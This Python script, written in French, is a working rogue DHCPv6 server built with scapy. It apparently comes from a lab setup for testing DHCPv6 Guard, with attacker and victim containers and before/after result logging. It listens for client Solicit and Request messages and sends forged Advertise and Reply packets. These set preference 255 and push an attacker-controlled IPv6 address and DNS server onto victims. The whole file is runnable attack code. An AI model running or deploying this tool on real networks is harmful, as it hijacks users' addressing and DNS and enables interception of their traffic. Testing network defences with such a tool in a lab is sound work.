#!/usr/bin/env python3
"""
faux_dhcpv6.py — Faux serveur DHCPv6 (Rogue DHCPv6 server)

Critère de réussite (CONTRAT.md §6) :
    une victime reçoit la configuration du faux serveur
    (vérifiable CÔTÉ VICTIME : ip -6 addr show dev eth1, et le DNS utilisé)

Ce script écoute les messages DHCPv6 des clients (Solicit, Request) et
répond À LA PLACE du vrai serveur Kea, avec une adresse IPv6 et un serveur
DNS contrôlés par l'attaquant. La Preference Option (opt 7) est mise à 255
pour inciter le client à accepter cette offre sans attendre d'autres
réponses (RFC 3315 §17.1.2 et §22.8).

Étapes :
  1. écouter les Solicit/Request des clients sur le port 547               -> _ecouter_clients
  2. répondre à un Solicit par un Advertise falsifié (pref=255)            -> _construire_reponse
  3. répondre à un Request par un Reply falsifié (adresse + DNS attaquant) -> _construire_reponse
  4. mesurer avant/après, noter dans le CSV                                -> log_resultat
  5. prévoir l'arrêt propre                                                -> SIGINT/SIGTERM

Usage dans le conteneur attacker (root requis pour les sockets bruts) :

  sudo python3 faux_dhcpv6.py --iface eth1 --phase avant --essai 1 \
      --adresse-offerte 2001:db8:10:10::dead --dns-faux 2001:db8:10:10::66 \
      --duree 20

Vérification manuelle après coup, CÔTÉ VICTIME :
  ip -6 addr show dev eth1
  cat /etc/resolv.conf   (ou resolvectl status eth1 selon l'image)
"""

import os
import signal
import sys
import threading
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "attaques"))
from common import base_arg_parser, log_resultat, mesurer_latence_ping  # noqa: E402

try:
    from scapy.all import Ether, IPv6, UDP, get_if_hwaddr, sendp, sniff
    from scapy.layers.dhcp6 import (
        DHCP6_Solicit, DHCP6_Request, DHCP6_Advertise, DHCP6_Reply,
        DHCP6OptClientId, DHCP6OptServerId, DHCP6OptIA_NA, DHCP6OptIAAddress,
        DHCP6OptDNSServers, DHCP6OptPref, DUID_LLT,
    )
except ImportError:
    sys.exit("[ERREUR] scapy (module dhcp6) n'est pas installé : pip install scapy")


class AttaqueFauxDHCPv6:
    def __init__(self, iface, adresse_offerte, dns_faux, validlft, preflft, dry_run):
        self.iface = iface
        self.adresse_offerte = adresse_offerte
        self.dns_faux = dns_faux
        self.validlft = validlft
        self.preflft = preflft
        self.dry_run = dry_run
        self.mac_attaquant = get_if_hwaddr(iface)
        self.duid_serveur = DUID_LLT(timeval=int(time.time()), lladdr=self.mac_attaquant)
        self.arret = threading.Event()
        self.solicits_vus = 0
        self.requests_vus = 0
        self.reponses_envoyees = 0

    # ---------- construction des réponses falsifiées ----------

    def _construire_reponse(self, pkt_client, type_reponse):
        """type_reponse : DHCP6_Advertise ou DHCP6_Reply. On reprend le
        Client Identifier et l'IAID du client (obligatoire pour qu'il
        accepte la réponse comme sienne), et on y attache notre propre
        adresse et notre propre DNS.
        """
        client_id = pkt_client[DHCP6OptClientId]
        iaid = pkt_client[DHCP6OptIA_NA].iaid if DHCP6OptIA_NA in pkt_client else 0

        ia_na = DHCP6OptIA_NA(
            iaid=iaid, T1=int(self.preflft * 0.5), T2=int(self.preflft * 0.8),
            ianaopts=[DHCP6OptIAAddress(
                addr=self.adresse_offerte, preflft=self.preflft, validlft=self.validlft,
            )],
        )

        dhcp = type_reponse(trid=pkt_client.trid) / client_id / DHCP6OptServerId(duid=self.duid_serveur)
        dhcp = dhcp / ia_na / DHCP6OptDNSServers(dnsservers=[self.dns_faux])
        if type_reponse is DHCP6_Advertise:
            dhcp = dhcp / DHCP6OptPref(prefval=255)  # "prends-moi sans attendre les autres"

        eth = Ether(src=self.mac_attaquant, dst=pkt_client[Ether].src)
        ip6 = IPv6(src="fe80::66", dst=pkt_client[IPv6].src)
        udp = UDP(sport=547, dport=546)
        return eth / ip6 / udp / dhcp

    # ---------- traitement des messages des clients ----------

    def _callback_client(self, pkt):
        if UDP not in pkt or pkt[UDP].dport != 547:
            return
        if DHCP6_Solicit in pkt:
            self.solicits_vus += 1
            print(f"[SOLICIT] vu depuis {pkt[IPv6].src} -> on répond en Advertise falsifié")
            self._envoyer(self._construire_reponse(pkt, DHCP6_Advertise))
        elif DHCP6_Request in pkt:
            self.requests_vus += 1
            print(f"[REQUEST] vu depuis {pkt[IPv6].src} -> on répond en Reply falsifié")
            self._envoyer(self._construire_reponse(pkt, DHCP6_Reply))

    def _envoyer(self, pkt):
        if self.dry_run:
            print(f"[DRY-RUN] réponse DHCPv6 falsifiée qui serait envoyée "
                  f"(adresse={self.adresse_offerte}, dns={self.dns_faux})")
        else:
            sendp(pkt, iface=self.iface, verbose=False)
        self.reponses_envoyees += 1

    def _ecouter_clients(self):
        filtre_bpf = "udp and dst port 547"
        sniff(
            iface=self.iface, filter=filtre_bpf,
            prn=self._callback_client,
            stop_filter=lambda p: self.arret.is_set(),
            store=False,
        )

    def executer(self, duree_s):
        t = threading.Thread(target=self._ecouter_clients, daemon=True)
        t.start()
        print(f"[*] Faux serveur DHCPv6 actif sur {self.iface} "
              f"(adresse={self.adresse_offerte}, dns={self.dns_faux}) pendant {duree_s:.0f}s...")
        print("    Ctrl+C pour arrêter proprement avant la fin.")

        def gerer_signal(signum, frame):
            print("\n[!] Arrêt demandé, fin propre de l'attaque...")
            self.arret.set()

        signal.signal(signal.SIGINT, gerer_signal)
        signal.signal(signal.SIGTERM, gerer_signal)

        fin = time.time() + duree_s
        while time.time() < fin and not self.arret.is_set():
            time.sleep(0.5)
        self.arret.set()
        time.sleep(0.5)


def main():
    parser = base_arg_parser(
        "Faux serveur DHCPv6 (rogue DHCPv6 server) pour tester le DHCPv6 Guard."
    )
    parser.add_argument("--adresse-offerte", default="2001:db8:10:10::dead",
                         help="Adresse IPv6 falsifiée offerte à la victime.")
    parser.add_argument("--dns-faux", default="2001:db8:10:10::66",
                         help="Adresse DNS falsifiée imposée à la victime.")
    parser.add_argument("--validlft", type=int, default=600,
                         help="Durée de validité de l'adresse offerte, en secondes (défaut : 600).")
    parser.add_argument("--preflft", type=int, default=300,
                         help="Durée préférée de l'adresse offerte, en secondes (défaut : 300).")
    parser.add_argument("--ping-cible", default=None,
                         help="Adresse à pinguer avant/après pour observer un effet (optionnel).")
    args = parser.parse_args()

    attaque = AttaqueFauxDHCPv6(
        iface=args.iface, adresse_offerte=args.adresse_offerte, dns_faux=args.dns_faux,
        validlft=args.validlft, preflft=args.preflft, dry_run=args.dry_run,
    )

    latence_avant = None
    if args.ping_cible and not args.dry_run:
        latence_avant = mesurer_latence_ping(args.ping_cible, args.iface, count=2)

    attaque.executer(args.duree)

    latence_apres = None
    if args.ping_cible and not args.dry_run:
        latence_apres = mesurer_latence_ping(args.ping_cible, args.iface, count=2)

    succes_provisoire = args.dry_run or attaque.reponses_envoyees > 0
    commentaire = (
        f"solicits_vus={attaque.solicits_vus}, requests_vus={attaque.requests_vus}, "
        f"reponses_envoyees={attaque.reponses_envoyees}, adresse={args.adresse_offerte}, "
        f"dns={args.dns_faux}. Vérifier côté victime : ip -6 addr show dev eth1 et le DNS utilisé. "
        f"{args.commentaire}".strip()
    )

    log_resultat(
        attaque="faux_dhcpv6",
        phase=args.phase,
        essai=args.essai,
        succes=succes_provisoire,
        cache_voisins=None,
        latence_ms=latence_apres if latence_apres is not None else latence_avant,
        faux_positif=False,
        commentaire=commentaire,
    )

    print(f"\n[FIN] solicits_vus={attaque.solicits_vus} requests_vus={attaque.requests_vus} "
          f"reponses_envoyees={attaque.reponses_envoyees} succes_provisoire={succes_provisoire}")
    print("[RAPPEL] Vérifier CÔTÉ VICTIME : ip -6 addr show dev eth1 (et le DNS utilisé)")


if __name__ == "__main__":
    main()
